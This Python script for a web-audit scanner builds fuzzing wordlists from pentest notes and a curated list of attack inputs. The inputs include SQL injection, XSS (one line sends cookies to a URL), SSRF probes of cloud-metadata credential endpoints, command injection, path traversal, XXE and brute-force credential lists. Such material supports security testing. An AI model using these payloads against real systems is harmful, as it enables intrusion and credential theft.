#!/usr/bin/env python3
"""
Extract fuzz payloads and paths from Obsidian Vault markdown into WEBAUDIT wordlists.

Usage (from repo root):
  python backend/scripts/import_vault_wordlists.py --vault "E:/Other/PenTest/Vault"
"""

from __future__ import annotations

import argparse
import re
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
OUT_DIR = REPO_ROOT / "data" / "wordlists"

# Markdown sources (relative to vault root)
SOURCES: dict[str, list[str]] = {
    "sqli.txt": [
        "cybersecurity_cheatsheets/SQL INJECTION FUNDAMENTALS.md",
        "HTB ACADEMY/WEB/SQL Injection Fundamentals/SQL Injections.md",
        "HTB ACADEMY/WEB/SQL Injection Fundamentals/SQLinjectionFund.md",
    ],
    "sqli_active.txt": [
        "cybersecurity_cheatsheets/SQL INJECTION FUNDAMENTALS.md",
        "HTB ACADEMY/WEB/SQL Injection Fundamentals/SQL Injections.md",
    ],
    "xss.txt": [
        "cybersecurity_cheatsheets/CROSS-SITE SCRIPTING (XSS).md",
    ],
    "ssrf.txt": [
        "HTB ACADEMY/WEB/Server-side Attacks/SSRF.md",
        "cybersecurity_cheatsheets/WEB ATTACKS.md",
    ],
    "ssrf_extended.txt": [
        "HTB ACADEMY/WEB/Server-side Attacks/SSRF.md",
    ],
    "command_injection.txt": [
        "cybersecurity_cheatsheets/COMMAND INJECTIONS.md",
        "HTB ACADEMY/WEB/Command Injections/Command Injections.md",
        "HTB ACADEMY/WEB/Command Injections/Filter Evasion.md",
        "HTB ACADEMY/WEB/Command Injections/Exploitation.md",
    ],
    "path_traversal.txt": [
        "HTB ACADEMY/WEB/File Inclusion/File Inclusion.md",
        "HTB ACADEMY/WEB/File Inclusion/File Disclosure.md",
    ],
    "lfi.txt": [
        "HTB ACADEMY/WEB/File Inclusion/File Inclusion.md",
        "HTB ACADEMY/WEB/File Inclusion/File Disclosure.md",
        "cybersecurity_cheatsheets/WEB ATTACKS.md",
    ],
    "open_redirect.txt": [
        "cybersecurity_cheatsheets/WEB ATTACKS.md",
    ],
    "xxe.txt": [
        "cybersecurity_cheatsheets/WEB ATTACKS.md",
    ],
    "ssti.txt": [],
    "nosql_injection.txt": [],
    "header_injection.txt": [],
    "prototype_pollution.txt": [],
    "insecure_deserialization.txt": [],
    "http_smuggling.txt": [],
}

# Classify extracted backtick tokens
SKIP_PREFIXES = (
    "curl ",
    "ffuf ",
    "wfuzz ",
    "hydra ",
    "mysql ",
    "sudo ",
    "python ",
    "php ",
    "bash",
    "echo ",
    "grep ",
    "nc ",
    "nmap ",
    "gobuster ",
    "wpscan ",
    "sqlmap ",
    "http://<",
    "https://<",
    "http://SERVER",
    "https://github.com",
    "https://www.",
    "[",
)

UNSAFE_MARKERS = (
    "sleep(",
    "SLEEP(",
    "UNION",
    "union select",
    "127.0.0.1",
    "169.254",
    "metadata.",
    "file://",
    "ftp://",
    "gopher://",
    "dict://",
    "php://",
    "expect://",
    "data://",
    "; id",
    "| whoami",
    "| id",
    "`id`",
    "$(id",
    "LOAD_FILE",
    "into outfile",
    "web shell",
    "<?php",
    "<!ENTITY",
    "xxe",
    "$where",
    "O:8:",
    "smuggling",
)


def _extract_backticks(text: str) -> list[str]:
    found: list[str] = []
    for m in re.finditer(r"`([^`\n]+)`", text):
        s = m.group(1).strip()
        if 2 <= len(s) <= 500:
            found.append(s)
    for block in re.findall(r"```(?:sql|php|xml|html)?\s*\n(.*?)```", text, re.S | re.I):
        for line in block.splitlines():
            line = line.strip()
            if line and not line.startswith("--") and len(line) <= 500:
                found.append(line)
    return found


def _is_payload_candidate(s: str, target: str) -> bool:
    low = s.lower()
    if any(s.startswith(p) for p in SKIP_PREFIXES):
        return False
    if " " in s and target not in ("command_injection.txt", "header_injection.txt"):
        if not any(x in low for x in ("union", "select", "or '", "and '", "order by", "script", "onerror")):
            if s.count(" ") > 3:
                return False
    if target == "sqli.txt":
        low = s.lower()
        if "select * from" in low and "'" not in s and "union" not in low:
            return False
        if low in ("order by", "select @@version"):
            return False
        return any(
            k in low
            for k in (
                "'",
                "union",
                " or ",
                " and ",
                "order by",
                "sleep",
                "@@",
                "information_schema",
                "--",
                "#",
                "1=1",
                "admin'",
                "')",
            )
        )

    rules: dict[str, tuple[str, ...]] = {
        "sqli.txt": (),
        "sqli_active.txt": ("'", "union", "select", "or ", "and ", "sleep", "--"),
        "xss.txt": ("<", "script", "onerror", "onload", "javascript:", "svg", "img", "plaintext"),
        "ssrf.txt": ("http://", "https://", "file://", "ftp://", "127.", "169.254", "[::", "localhost", "internal"),
        "ssrf_extended.txt": ("http://", "169.254", "metadata", "localtest", "file://", "127."),
        "command_injection.txt": (";", "|", "&", "%0a", "$(", "`", "whoami", "id", "cat ", "ping"),
        "path_traversal.txt": ("../", "..\\", "/etc/", "windows", "passwd", "win.ini"),
        "lfi.txt": ("/etc/", "php://", "....", "%2e", "filter", "expect://", "data://", "zip://", "phar://"),
        "open_redirect.txt": ("//", "http://", "https://", "evil", "%2f%2f"),
        "xxe.txt": ("<!entity", "<!DOCTYPE", "SYSTEM", "file://", "php://"),
        "ssti.txt": ("{{", "${", "#{", "<%"),
        "nosql_injection.txt": ("$gt", "$ne", "$where", "$regex", "';"),
        "header_injection.txt": ("\\r\\n", "%0d%0a", "x-injected"),
        "prototype_pollution.txt": ("__proto__", "constructor"),
        "insecure_deserialization.txt": ("O:", "rce", "__proto__", "serialize"),
        "http_smuggling.txt": ("\\r\\n", "content-length", "transfer-encoding"),
    }
    keys = rules.get(target, ())
    return any(k in low for k in keys) if keys else False


def _needs_unsafe_prefix(s: str, target: str) -> bool:
    low = s.lower()
    if target in ("ssrf.txt", "ssrf_extended.txt"):
        return True
    if any(m in low for m in UNSAFE_MARKERS):
        return True
    if target == "command_injection.txt":
        return True
    if target == "sqli.txt" and any(x in low for x in ("union", "sleep", "load_file", "outfile", "information_schema")):
        return True
    if target == "sqli_active.txt" and "sleep" in low:
        return True
    return False


def _normalize_sqli(s: str) -> str:
    s = s.strip()
    if s.lower().startswith("cn'"):
        s = "'" + s[3:]
    return s


def _dedupe(lines: list[str]) -> list[str]:
    seen: set[str] = set()
    out: list[str] = []
    for line in lines:
        key = line.strip()
        if not key or key in seen:
            continue
        seen.add(key)
        out.append(key)
    return out


def _header(name: str, sources: list[str]) -> str:
    src = ", ".join(sources) if sources else "builtins + manual"
    return f"# Imported from Vault: {src}\n# Re-run: python backend/scripts/import_vault_wordlists.py --vault <path>\n"


# Curated additions (always merged after extraction)
CURATED: dict[str, list[str]] = {
    "sqli.txt": [
        "' OR '1'='1",
        "1' AND '1'='1",
        "admin' or '1'='1",
        "admin')-- -",
        "' OR 1=1--",
        "1' OR '1'='1'--",
        "') OR ('1'='1",
        "' OR 1=1#",
        "1 OR 1=1",
        "' order by 1-- -",
        "' order by 2-- -",
        "' order by 3-- -",
    ],
    "sqli_active.txt": [
        "'",
        "' OR '1'='1'--",
        "admin'--",
        "1 AND 1=2 UNION SELECT 'WEBAUDIT_SQLI'--",
        "' UNION SELECT NULL,NULL--",
        "' UNION select 1,@@version,3-- -",
        "1' AND SLEEP(3)--",
        "' UNION SELECT NULL,NULL,NULL--",
        "cn' UNION select 1,database(),2,3-- -",
    ],
    "xss.txt": [
        "<script>alert(1)</script>",
        "<script>alert(window.origin)</script>",
        "<plaintext>",
        "<img src=x onerror=alert(1)>",
        "<img src=\"\" onerror=alert(window.origin)>",
        "\"><svg/onload=alert(1)>",
        "javascript:alert(1)",
        "<script>new Image().src='http://127.0.0.1/?c='+document.cookie</script>",
        "<body onload=alert(1)>",
        "'\"><iframe src=javascript:alert(1)>",
    ],
    "ssrf.txt": [
        "!http://127.0.0.1/",
        "!http://127.0.0.1:80/",
        "!http://127.0.0.1:8080/",
        "!http://[::1]/",
        "!http://localhost/",
        "!http://169.254.169.254/",
        "!http://0.0.0.0/",
        "!file:///etc/passwd",
        "!ftp://127.0.0.1/",
    ],
    "ssrf_extended.txt": [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://localtest.me/",
        "http://127.0.0.1:80/",
        "http://127.0.0.1:5000/",
        "http://127.0.0.1:8080/",
        "http://internal.app.local/",
        "http://127.0.0.1/latest/meta-data/",
        "file:///etc/passwd",
        "file:///proc/self/environ",
        "http://[::ffff:169.254.169.254]/",
    ],
    "command_injection.txt": [
        "!;id",
        "!|id",
        "!&id",
        "!&&id",
        "!||id",
        "!`id`",
        "!$(id)",
        "!%0aid",
        "!;whoami",
        "!|whoami",
        "!%09id",
        "!${IFS}id",
        "!{id,}",
    ],
    "path_traversal.txt": [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "....//....//etc/passwd",
        "/etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc%252fpasswd",
    ],
    "lfi.txt": [
        "/etc/passwd",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=convert.base64-encode/resource=index.php",
        "!php://input",
        "!expect://id",
        "!data://text/plain,<?php phpinfo();?>",
        "!zip://test.zip%23shell.php",
    ],
    "open_redirect.txt": [
        "//evil.com",
        "https://evil.com",
        "/\\evil.com",
        "////evil.com",
        "https:evil.com",
        "javascript:alert(1)",
        "%2f%2fevil.com",
    ],
    "xxe.txt": [
        "!<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        "!<!ENTITY xxe SYSTEM \"http://127.0.0.1:8000/xxe\">",
        "!<!ENTITY % xxe SYSTEM \"file:///etc/passwd\">",
    ],
    "ssti.txt": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "{{config}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "<%= 7*7 %>",
    ],
    "nosql_injection.txt": [
        '{"$gt": ""}',
        '{"$ne": null}',
        "!{\"$where\": \"1==1\"}",
        "'; return true; var a='",
        "admin' || '1'=='1",
    ],
    "header_injection.txt": [
        "test\r\nX-Injected: true",
        "test%0d%0aX-Injected: true",
    ],
    "prototype_pollution.txt": [
        '{"__proto__":{"polluted":true}}',
        '{"constructor":{"prototype":{"polluted":true}}}',
    ],
    "insecure_deserialization.txt": [
        "!O:8:\"stdClass\":0:{}",
        '!{"rce":"__proto__"}',
    ],
    "http_smuggling.txt": [
        "!GET / HTTP/1.1\r\nHost: localhost\r\nContent-Length: 6\r\n\r\n0\r\n\r\n",
    ],
    "common_dirs.txt": [],  # handled separately
    "sensitive_paths.txt": [
        "/.env",
        "/.env.local",
        "/.env.production",
        "/.env.backup",
        "/.git/HEAD",
        "/.git/config",
        "/.gitignore",
        "/backup.sql",
        "/backup.zip",
        "/db.sql",
        "/database.sql",
        "/dump.sql",
        "/config.php.bak",
        "/wp-config.php.bak",
        "/wp-config.php",
        "/.DS_Store",
        "/web.config",
        "/phpinfo.php",
        "/info.php",
        "/server-status",
        "/server-info",
        "/.aws/credentials",
        "/debug/default/view",
        "/actuator/env",
        "/actuator/health",
        "/swagger.json",
        "/swagger-ui.html",
        "/api-docs",
        "/openapi.json",
        "/graphql",
        "/graphiql",
        "/.svn/entries",
        "/.hg/",
        "/composer.json",
        "/package.json",
        "/yarn.lock",
        "/.npmrc",
        "/id_rsa",
        "/.ssh/id_rsa",
        "/crossdomain.xml",
        "/security.txt",
        "/robots.txt",
        "/sitemap.xml",
    ],
    "admin_paths.txt": [
        "/admin",
        "/administrator",
        "/admin/login",
        "/wp-admin",
        "/wp-login.php",
        "/login",
        "/signin",
        "/dashboard",
        "/manager",
        "/console",
        "/phpmyadmin",
        "/adminer.php",
        "/user/login",
        "/account/login",
    ],
    "bruteforce_usernames.txt": [
        "admin",
        "administrator",
        "root",
        "test",
        "user",
        "guest",
        "demo",
        "operator",
        "manager",
        "webadmin",
        "sysadmin",
        "postgres",
        "mysql",
        "wordpress",
        "wp",
    ],
    "bruteforce_passwords.txt": [
        "password",
        "Password1",
        "admin",
        "123456",
        "12345678",
        "qwerty",
        "letmein",
        "welcome",
        "changeme",
        "P@ssw0rd",
        "password123",
        "admin123",
        "root",
        "toor",
        "test",
        "guest",
    ],
}

COMMON_DIR_PATHS = [
    "admin", "api", "login", "dashboard", "upload", "uploads", "files", "assets", "static",
    "backup", "config", ".env", ".git", "wp-admin", "wp-content", "wp-includes",
    "phpmyadmin", "adminer", "api/v1", "api/v2", "graphql", "swagger", "docs",
    "health", "status", "debug", "test", "dev", "staging", "internal", "private",
    "secret", "secrets", "tmp", "temp", "logs", "log", "console", "manager",
    "user", "users", "account", "accounts", "register", "signup", "signin",
    "auth", "oauth", "token", "v1", "v2", "rest", "actuator", "metrics",
    "server-status", "phpinfo", "info.php", "config.php", "settings",
    "includes", "include", "vendor", "node_modules", "storage", "media",
    "images", "img", "css", "js", "scripts", "cgi-bin", "bin",
]


def import_vault(vault_root: Path, out_dir: Path) -> dict[str, int]:
    out_dir.mkdir(parents=True, exist_ok=True)
    counts: dict[str, int] = {}

    for filename, rel_paths in SOURCES.items():
        extracted: list[str] = []
        for rel in rel_paths:
            path = vault_root / rel
            if not path.is_file():
                continue
            text = path.read_text(encoding="utf-8", errors="replace")
            for raw in _extract_backticks(text):
                if not _is_payload_candidate(raw, filename):
                    continue
                if filename.startswith("sqli"):
                    raw = _normalize_sqli(raw)
                if _needs_unsafe_prefix(raw, filename) and not raw.startswith("!"):
                    extracted.append("!" + raw)
                else:
                    extracted.append(raw)

        merged = _dedupe(CURATED.get(filename, []) + extracted)
        body = "\n".join(merged) + "\n"
        (out_dir / filename).write_text(body, encoding="utf-8")
        counts[filename] = len(merged)

    # Files not in SOURCES but in CURATED only
    for filename in (
        "sensitive_paths.txt",
        "admin_paths.txt",
        "bruteforce_usernames.txt",
        "bruteforce_passwords.txt",
    ):
        if filename in counts:
            continue
        merged = _dedupe(CURATED.get(filename, []))
        body = "\n".join(merged) + "\n"
        (out_dir / filename).write_text(body, encoding="utf-8")
        counts[filename] = len(merged)

    dirs = _dedupe(COMMON_DIR_PATHS + CURATED.get("common_dirs.txt", []))
    body = "\n".join(dirs) + "\n"
    (out_dir / "common_dirs.txt").write_text(body, encoding="utf-8")
    counts["common_dirs.txt"] = len(dirs)

    return counts


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--vault",
        default="E:/Other/PenTest/Vault",
        help="Path to Obsidian Vault",
    )
    parser.add_argument(
        "--out",
        default=str(OUT_DIR),
        help="Output wordlists directory",
    )
    args = parser.parse_args()
    vault = Path(args.vault).expanduser().resolve()
    out = Path(args.out).expanduser().resolve()
    if not vault.is_dir():
        raise SystemExit(f"Vault not found: {vault}")
    counts = import_vault(vault, out)
    print(f"Wrote wordlists to {out}")
    for name, n in sorted(counts.items()):
        print(f"  {name}: {n} lines")


if __name__ == "__main__":
    main()
